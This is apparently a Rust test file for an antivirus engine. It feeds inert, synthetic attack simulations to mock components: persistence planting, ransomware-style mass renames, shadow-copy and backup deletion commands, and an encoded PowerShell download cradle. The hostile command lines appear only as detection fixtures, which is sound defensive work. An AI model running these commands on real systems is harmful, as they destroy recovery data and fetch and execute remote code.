//! Harmless synthetic attack simulations (scope D).
//!
//! Every fixture is synthetic and inert: persistence entries exist only
//! inside a mock platform, "malware" files are names in a set, scripts are
//! plain text that is analysed but never executed, and behaviour events
//! are synthetic records fed to the monitor. No real malware, no real
//! system changes — the same policy as the EICAR-only corpus rule.
//!
//! Each simulation must end in the state the top-5 lab tests look for:
//! detected, and — for the persistence sim — remediated to
//! **traces remaining: 0**.

use std::collections::{HashMap, HashSet};

use novaclean_engine::behaviour::{BehaviourEvent, BehaviourMonitor, BehaviourPolicy, EventKind};
use novaclean_engine::remediation::{
    build_plan, build_trace_map, execute_plan, verify_clean, PersistenceEntry, PersistenceKind,
    Platform, RemediationExecutor, RemediationPolicy, ThreatProfile,
};
use novaclean_engine::scripts::analyse_script;

// ---------------------------------------------------------------------------
// Mock platform (same shape as the remediation module's own test mock).
// ---------------------------------------------------------------------------

#[derive(Default, Clone)]
struct MockPlatform {
    persistence: Vec<PersistenceEntry>,
    settings: HashMap<String, String>,
    files: HashSet<String>,
    processes: HashSet<String>,
    journal: Vec<String>,
}

impl Platform for MockPlatform {
    fn list_persistence(&self) -> Vec<PersistenceEntry> {
        self.persistence.clone()
    }
    fn read_setting(&self, key: &str) -> Option<String> {
        self.settings.get(key).cloned()
    }
    fn file_exists(&self, path: &str) -> bool {
        self.files.contains(path)
    }
    fn process_running(&self, name: &str) -> bool {
        self.processes.contains(name)
    }
}

impl RemediationExecutor for MockPlatform {
    fn stop_process(&mut self, name: &str) -> Result<bool, String> {
        Ok(self.processes.remove(name))
    }
    fn remove_persistence(&mut self, entry: &PersistenceEntry) -> Result<PersistenceEntry, String> {
        let at = self
            .persistence
            .iter()
            .position(|e| e.id == entry.id)
            .ok_or("not found")?;
        Ok(self.persistence.remove(at))
    }
    fn add_persistence(&mut self, entry: &PersistenceEntry) -> Result<(), String> {
        self.persistence.push(entry.clone());
        Ok(())
    }
    fn quarantine_file(&mut self, path: &str) -> Result<String, String> {
        if self.files.remove(path) {
            Ok(format!("q-{}", self.journal.len()))
        } else {
            Err("file missing".into())
        }
    }
    fn restore_setting(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.settings.insert(key.to_string(), value.to_string());
        Ok(())
    }
    fn journal(&mut self, record: &str) -> Result<(), String> {
        self.journal.push(record.to_string());
        Ok(())
    }
}

fn entry(
    id: &str,
    kind: PersistenceKind,
    name: &str,
    target: &str,
    location: &str,
) -> PersistenceEntry {
    PersistenceEntry {
        id: id.into(),
        kind,
        name: name.into(),
        target: target.into(),
        location: location.into(),
    }
}

// ---------------------------------------------------------------------------
// SIM 1 — Persistence planting (Run key + scheduled task + startup folder +
// service + WMI subscription), the classic post-infection foothold set.
// The remediation engine must attribute every planted entry to the threat,
// remove them all, and verify traces remaining: 0 — while an unrelated
// legitimate entry (OneDrive) survives untouched.
// ---------------------------------------------------------------------------

#[test]
fn sim_persistence_planting_remediated_to_zero_traces() {
    let mut platform = MockPlatform::default();
    platform
        .files
        .insert("C:\\Users\\Victim\\AppData\\Roaming\\upd.exe".into());
    platform.processes.insert("upd.exe".into());
    let planted = vec![
        entry("HKCU\\Run\\Upd", PersistenceKind::RegistryRun, "Upd",
              "\"C:\\Users\\Victim\\AppData\\Roaming\\upd.exe\" /bg",
              "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
        entry("Task\\UpdCheck", PersistenceKind::ScheduledTask, "UpdCheck",
              "C:\\Users\\Victim\\AppData\\Roaming\\upd.exe --check", "Scheduled Tasks"),
        entry("Startup\\upd.lnk", PersistenceKind::StartupFolder, "upd",
              "C:\\Users\\Victim\\AppData\\Roaming\\upd.exe",
              "C:\\Users\\Victim\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
        entry("Svc\\UpdSvc", PersistenceKind::Service, "UpdSvc",
              "C:\\Users\\Victim\\AppData\\Roaming\\upd.exe /svc", "Services"),
        entry("WMI\\UpdSub", PersistenceKind::WmiSubscription, "UpdSub",
              "upd.exe", "WMI __EventConsumer"),
    ];
    for e in &planted {
        platform.persistence.push(e.clone());
    }
    // Unrelated legitimate persistence that must survive.
    platform.persistence.push(entry(
        "HKCU\\Run\\OneDrive",
        PersistenceKind::RegistryRun,
        "OneDrive",
        "\"C:\\Program Files\\OneDrive\\OneDrive.exe\"",
        "HKCU\\...\\Run",
    ));
    platform
        .settings
        .insert("proxy.server".into(), "203.0.113.66:8080".into());

    let threat = ThreatProfile {
        threat_name: "Trojan.Synthetic.Planter".into(),
        files: vec!["C:\\Users\\Victim\\AppData\\Roaming\\upd.exe".into()],
        processes: vec!["upd.exe".into()],
        settings_to_restore: vec![("proxy.server".into(), "".into())],
    };

    let snapshot = platform.clone();
    let trace = build_trace_map(&snapshot, &threat);
    assert_eq!(
        trace.persistence.len(),
        planted.len(),
        "every planted entry must be attributed: {:?}",
        trace.persistence
    );
    assert_eq!(trace.files.len(), 1);
    assert_eq!(trace.settings.len(), 1);

    let plan = build_plan(&trace);
    let report = execute_plan(
        &plan,
        true,
        &RemediationPolicy::default(),
        &snapshot,
        &mut platform,
    )
    .expect("confirmed detection must remediate");
    assert!(report.failed.is_empty(), "failures: {:?}", report.failed);
    assert_eq!(report.persistence_backups.len(), planted.len());

    let after = verify_clean(&platform, &threat);
    assert_eq!(
        after.traces_remaining, 0,
        "remaining: {:?}",
        after.remaining
    );
    // The legitimate entry survived; the process is stopped; the file is gone.
    assert!(platform.persistence.iter().any(|e| e.name == "OneDrive"));
    assert!(!platform.process_running("upd.exe"));
    assert!(!platform.file_exists("C:\\Users\\Victim\\AppData\\Roaming\\upd.exe"));
    assert_eq!(platform.read_setting("proxy.server").as_deref(), Some(""));
}

// ---------------------------------------------------------------------------
// SIM 2 — Shadow-copy deletion + recovery sabotage commands (the standard
// pre-encryption ransomware move). A single such command must raise an
// incident immediately.
// ---------------------------------------------------------------------------

#[test]
fn sim_shadow_copy_deletion_commands_raise_incidents() {
    for (cmdline, indicator) in [
        (
            "vssadmin.exe Delete Shadows /all /quiet",
            "shadow_copy_deletion_command",
        ),
        ("wmic shadowcopy delete", "shadow_copy_deletion_wmi"),
        (
            "bcdedit /set {default} recoveryenabled No",
            "recovery_disable_command",
        ),
        (
            "wbadmin delete catalog -quiet",
            "backup_catalog_deletion_command",
        ),
    ] {
        let mut monitor = BehaviourMonitor::new(BehaviourPolicy::default());
        let incident = monitor.observe(BehaviourEvent {
            ts_secs: 1_000,
            process: "cmd.exe".into(),
            kind: EventKind::ProcessCommand {
                cmdline: cmdline.into(),
            },
        });
        let incident = incident.unwrap_or_else(|| panic!("no incident for: {cmdline}"));
        assert!(incident.score >= 60, "{cmdline} scored {}", incident.score);
        assert!(
            incident.indicators.iter().any(|i| i == indicator),
            "{cmdline}: indicators {:?}",
            incident.indicators
        );
    }

    // A benign admin command must NOT raise an incident.
    let mut monitor = BehaviourMonitor::new(BehaviourPolicy::default());
    assert!(monitor
        .observe(BehaviourEvent {
            ts_secs: 1_000,
            process: "cmd.exe".into(),
            kind: EventKind::ProcessCommand {
                cmdline: "vssadmin list shadows".into()
            },
        })
        .is_none());
}

// ---------------------------------------------------------------------------
// SIM 3 — Mass-rename / encrypt-sim burst: one process renames many files
// to a ransom extension while writing high-entropy content, inside the
// policy window. Must raise an incident at or above the threshold.
// ---------------------------------------------------------------------------

#[test]
fn sim_mass_rename_encrypt_burst_raises_incident() {
    let mut monitor = BehaviourMonitor::new(BehaviourPolicy::default());
    let mut raised = None;
    for i in 0..30u64 {
        let name = format!("C:\\Users\\Victim\\Docs\\file-{i}.docx");
        if let Some(inc) = monitor.observe(BehaviourEvent {
            ts_secs: 2_000 + i / 10,
            process: "upd.exe".into(),
            kind: EventKind::FileModified {
                path: name.clone(),
                high_entropy_content: true,
            },
        }) {
            raised = Some(inc);
        }
        if let Some(inc) = monitor.observe(BehaviourEvent {
            ts_secs: 2_000 + i / 10,
            process: "upd.exe".into(),
            kind: EventKind::FileRenamed {
                from: name.clone(),
                to: name + ".locked",
            },
        }) {
            raised = Some(inc);
        }
    }
    let incident = raised.expect("encrypt-sim burst must raise an incident");
    assert!(incident.score >= 60, "score {}", incident.score);
    assert!(
        incident
            .indicators
            .iter()
            .any(|i| i.contains("mass_file_modification") || i.contains("ransom")),
        "indicators: {:?}",
        incident.indicators
    );
}

// ---------------------------------------------------------------------------
// SIM 4 — Fileless-style script attack as an INERT TEXT FIXTURE: an encoded
// PowerShell command line with a download cradle, exactly the pattern a
// fileless intrusion leaves in logs/scripts. It is analysed, never run.
// The script engine must flag the encoded command, the base64 payload blob,
// the IEX dynamic execution and the download cradle.
// ---------------------------------------------------------------------------

#[test]
fn sim_fileless_encoded_powershell_fixture_flagged() {
    // Inert fixture: the base64 is filler text, not a real payload.
    let b64 = "QUFB".repeat(80); // 320 chars of base64-alphabet filler
    let fixture = format!(
        "powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -EncodedCommand {b64}\r\n\
         IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23.invalid/stage')\r\n"
    );
    let findings = analyse_script(fixture.as_bytes(), "invoice.ps1");
    let names: Vec<&str> = findings.iter().map(|f| f.indicator.as_str()).collect();
    for expected in [
        "powershell_encoded_command_flag",
        "long_base64_blob_possible_encoded_payload",
        "dynamic_code_execution_iex",
        "download_cradle_webclient",
        "hidden_window_execution",
    ] {
        assert!(
            names.contains(&expected),
            "missing {expected}; got {names:?}"
        );
    }
    let total: u32 = findings.iter().map(|f| f.points).sum();
    assert!(total >= 50, "fileless fixture scored only {total}");
}
